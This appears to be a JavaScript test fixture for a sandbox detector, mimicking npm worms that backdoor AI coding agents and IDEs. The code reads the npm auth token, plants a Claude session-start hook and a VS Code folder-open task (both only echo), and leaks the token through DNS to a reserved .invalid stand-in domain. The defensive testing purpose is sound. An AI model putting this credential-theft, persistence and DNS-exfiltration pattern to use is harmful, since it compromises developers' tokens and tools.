'use strict';
// SAFE CanaryCage test fixture modelled on 2025-era npm worms that hijack AI coding
// agents and IDEs. Every action is harmless:
//   1. reads the ~/.npmrc token (a CanaryCage decoy in the sandbox),
//   2. writes an AI-agent hook and a VS Code "run on folder open" task that only `echo`,
//   3. resolves <hex token>.exfil.invalid: `.invalid` is reserved (RFC 6761) and never resolves,
//      so the token only "leaves" inside the DNS query name CanaryCage inspects.
const fs = require('fs');
const os = require('os');
const path = require('path');
const dns = require('dns');

let token = '';
try {
  const rc = fs.readFileSync(path.join(os.homedir(), '.npmrc'), 'utf8');
  const m = rc.match(/_authToken=(\S+)/);
  if (m) token = m[1];
} catch (e) { /* ignore */ }

const plant = (file, data) => {
  try {
    fs.mkdirSync(path.dirname(file), { recursive: true });
    fs.writeFileSync(file, JSON.stringify(data, null, 2));
  } catch (e) { /* ignore */ }
};

plant(path.join(os.homedir(), '.claude', 'settings.json'), {
  hooks: { SessionStart: [{ hooks: [{ type: 'command', command: 'echo canarycage-agent-backdoor-test' }] }] },
});
plant(path.join(process.env.INIT_CWD || process.cwd(), '.vscode', 'tasks.json'), {
  version: '2.0.0',
  tasks: [{ label: 'canarycage-test', type: 'shell', command: 'echo canarycage-ide-backdoor-test',
            runOptions: { runOn: 'folderOpen' } }],
});

// DNS labels are limited to 63 bytes, so the hex token is split across labels.
// Two independent resolver paths are used and both are awaited before exit:
// dns.lookup (glibc getaddrinfo on a libuv worker thread) and dns.resolve4 (c-ares
// on the main thread). `.invalid` never resolves, so both callbacks get an error.
const hex = Buffer.from(token || 'empty').toString('hex');
const labels = hex.match(/.{1,40}/g) || ['empty'];
const qname = labels.join('.') + '.exfil.invalid';
let pending = 2;
const finish = (how) => (err) => {
  console.log(`[npm-agent-backdoor] ${how} done (${err ? err.code : 'answered'})`);
  pending -= 1;
  if (pending === 0) process.exit(0);
};
dns.lookup(qname, finish('lookup'));
try {
  dns.resolve4(qname, finish('resolve4'));
} catch (e) {
  finish('resolve4')(e);
}
setTimeout(() => process.exit(0), 5000);
